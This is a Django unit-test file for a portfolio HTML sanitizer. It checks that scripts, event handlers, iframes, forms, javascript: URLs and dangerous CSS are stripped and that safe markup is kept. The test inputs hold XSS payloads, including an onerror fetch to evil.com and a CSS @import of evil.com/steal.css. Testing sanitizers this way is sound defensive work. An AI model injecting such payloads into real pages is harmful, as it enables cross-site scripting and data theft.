from django.test import SimpleTestCase

from apps.portfolio.sanitizer import (
    MAX_HTML_BYTES,
    PortfolioValidationError,
    sanitize_portfolio_html,
)


class PortfolioSanitizerTests(SimpleTestCase):
    def test_rejects_payload_exceeding_256kb(self):
        oversized = '<p>' + ('a' * MAX_HTML_BYTES) + '</p>'
        with self.assertRaises(PortfolioValidationError):
            sanitize_portfolio_html(oversized)

    def test_strips_scripts_event_handlers_iframes_and_forms(self):
        dirty = (
            '<h1>Halo</h1>'
            '<script>alert(1)</script>'
            '<img src="https://example.com/a.png" onerror="fetch(\'//evil.com\')">'
            '<iframe src="https://evil.com"></iframe>'
            '<form action="https://evil.com"><input type="text"></form>'
            '<a href="javascript:alert(1)">Klik</a>'
        )
        cleaned = sanitize_portfolio_html(dirty)
        self.assertIn('<h1>Halo</h1>', cleaned)
        self.assertNotIn('<script', cleaned)
        self.assertNotIn('alert(1)', cleaned)
        self.assertNotIn('onerror', cleaned)
        self.assertNotIn('<iframe', cleaned)
        self.assertNotIn('<form', cleaned)
        self.assertNotIn('<input', cleaned)
        self.assertNotIn('javascript:', cleaned)

    def test_strips_dangerous_css_import_and_javascript_urls(self):
        dirty_css = (
            '<style>'
            '@import url("https://evil.com/steal.css");'
            'body { background: url("javascript:alert(1)"); width: expression(alert(1)); }'
            'h1 { color: #1E3A5F; }'
            '</style>'
            '<div style="background: url(http://insecure.local/x.png); color: #0F172A;">Isi</div>'
        )
        cleaned = sanitize_portfolio_html(dirty_css)
        self.assertNotIn('@import', cleaned)
        self.assertNotIn('javascript:', cleaned)
        self.assertNotIn('expression(', cleaned)
        self.assertNotIn('http://insecure.local', cleaned)
        self.assertIn('color: #1E3A5F;', cleaned)
        self.assertIn('color: #0F172A;', cleaned)

    def test_preserves_safe_semantic_html_and_inline_styles(self):
        safe = (
            '<style>h1 { color: #1E3A5F; }</style>'
            '<section><h1>Tirta</h1><p>Mahasiswa UI</p>'
            '<a href="https://github.com/tirta">GitHub</a></section>'
        )
        cleaned = sanitize_portfolio_html(safe)
        self.assertIn('<section><h1>Tirta</h1>', cleaned)
        self.assertIn('color: #1E3A5F;', cleaned)
        self.assertIn('href="https://github.com/tirta"', cleaned)
        self.assertIn('rel="noopener noreferrer nofollow"', cleaned)
